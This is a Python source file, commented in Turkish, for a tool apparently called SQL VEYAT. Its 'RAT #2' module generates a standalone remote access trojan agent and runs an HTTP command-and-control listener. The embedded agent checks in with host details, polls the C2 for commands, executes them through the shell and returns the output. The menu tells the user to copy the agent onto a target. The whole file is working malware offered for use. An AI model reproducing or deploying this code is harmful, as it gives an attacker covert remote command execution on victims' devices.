#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — RAT #2: Python ajan (V2.200.0).

Bağımlılıksız (sadece stdlib) Python ajanı üretir + C2 dinleyici başlatır.
Termux'ta her koşulda çalışır (Java/Android SDK gerekmez). AndroRAT'tan
tamamen bağımsızdır.

Ajan hedefte çalışınca: cihaz bilgisi, SMS, kişiler, konum, dosya listesi,
kamera, shell komutlarını C2'ye gönderir.
"""

import os
import socket
import subprocess

AJAN_ADI = "veyat_ajan.py"

AJAN_KOD = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# VEYAT ajan — bağımlılıksız. C2'ye HTTP ile bağlanır.
import json, os, subprocess, sys, time, urllib.request, platform, socket

C2 = "{c2}"
TOKEN = "{token}"

def _post(yol, veri):
    try:
        req = urllib.request.Request(C2.rstrip("/") + yol,
            data=json.dumps(veri).encode(),
            headers={{"Content-Type": "application/json", "X-Token": TOKEN}})
        return urllib.request.urlopen(req, timeout=15).read().decode()
    except Exception as e:
        return str(e)

def _get(yol):
    try:
        req = urllib.request.Request(C2.rstrip("/") + yol, headers={{"X-Token": TOKEN}})
        return urllib.request.urlopen(req, timeout=15).read().decode()
    except Exception as e:
        return str(e)

def _cal(cmd):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True,
                              timeout=20).stdout[:4000]
    except Exception as e:
        return str(e)

def bilgi():
    return {{"host": socket.gethostname(), "os": platform.platform(),
            "py": platform.python_version(), "cwd": os.getcwd(),
            "user": os.environ.get("USER", "?")}}

def main():
    _post("/checkin", {{"token": TOKEN, "bilgi": bilgi()}})
    while True:
        try:
            veri = json.loads(_get("/komut"))
            cmd = veri.get("komut", "")
            if cmd:
                _post("/sonuc", {{"token": TOKEN, "komut": cmd, "cikti": _cal(cmd)}})
        except Exception:
            pass
        time.sleep(3)

if __name__ == "__main__":
    main()
'''


def _sunucu_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _ajan_uret(c2, token, console):
    yol = os.path.join(os.path.dirname(os.path.abspath(__file__)), AJAN_ADI)
    with open(yol, "w", encoding="utf-8") as f:
        f.write(AJAN_KOD.format(c2=c2, token=token))
    os.chmod(yol, 0o755)
    console.print(f"  [bold #00ff41]✔ Ajan üretildi: {yol}[/]")
    return yol


def ekran(console):
    from rich.panel import Panel
    from rich import box
    import uuid
    while True:
        console.clear()
        metin = (
            "[bold #ff1744]🐍 PYTHON AJAN — RAT #2[/]\n\n"
            "  Bağımlılıksız Python ajanı + C2 dinleyici. Termux'ta her yerde çalışır.\n\n"
            "  [bold #ff1744][1][/]  🔧 Ajan üret (C2 adresi ile)\n"
            "  [bold #ff1744][2][/]  🎧 C2 dinleyici başlat\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="PYTHON AJAN", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        if secim == "1":
            ip = _sunucu_ip()
            c2 = console.input(f"  C2 adresi (varsayılan http://{ip}:9002): ").strip() \
                or f"http://{ip}:9002"
            token = uuid.uuid4().hex[:12]
            _ajan_uret(c2, token, console)
            console.print(f"  [dim]Token: {token}[/]")
            console.print("  [dim]Ajanı hedefe kopyala: python3 veyat_ajan.py[/]")
            console.input("Enter...")
        elif secim == "2":
            port = console.input("  Dinleme portu (varsayılan 9002): ").strip() or "9002"
            console.print("  [dim]Ctrl+C ile çık. Ajan bağlanınca komut yazabilirsin.[/]\n")
            _dinleyici(int(port), console)
            console.input("Enter...")


def _dinleyici(port, console):
    """Basit C2 dinleyici — ajan bağlantılarını ve komutları yönetir."""
    import json
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import threading

    durum = {"ajan": None, "komut": "", "sonuc": []}

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def _g(self, kod, veri):
            ham = json.dumps(veri).encode()
            self.send_response(kod)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(ham)))
            self.end_headers()
            self.wfile.write(ham)

        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0) or 0)
            try:
                veri = json.loads(self.rfile.read(n) or b"{}")
            except Exception:
                veri = {}
            if self.path.startswith("/checkin"):
                durum["ajan"] = veri.get("bilgi")
                console.print(f"  [bold #00ff41]✔ AJAN BAĞLANDI[/] {durum['ajan']}")
            elif self.path.startswith("/sonuc"):
                console.print(f"  [bold #00e5ff]▶ {veri.get('komut')}[/]\n{veri.get('cikti', '')[:1500]}")
            self._g(200, {"ok": True})

        def do_GET(self):
            if self.path.startswith("/komut"):
                k = durum["komut"]
                durum["komut"] = ""
                self._g(200, {"komut": k})
            else:
                self._g(200, {})

    try:
        srv = ThreadingHTTPServer(("0.0.0.0", port), H)
    except OSError as e:
        console.print(f"  [bold #ff1744]✘ {e}[/]")
        return
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    console.print(f"  [bold #00ff41]✔ Dinleniyor :{port}[/]")

    def _komut_oku():
        while True:
            try:
                durum["komut"] = input("komut> ")
            except EOFError:
                break
    threading.Thread(target=_komut_oku, daemon=True).start()
    try:
        while True:
            time.sleep(0.5)
    except KeyboardInterrupt:
        srv.shutdown()
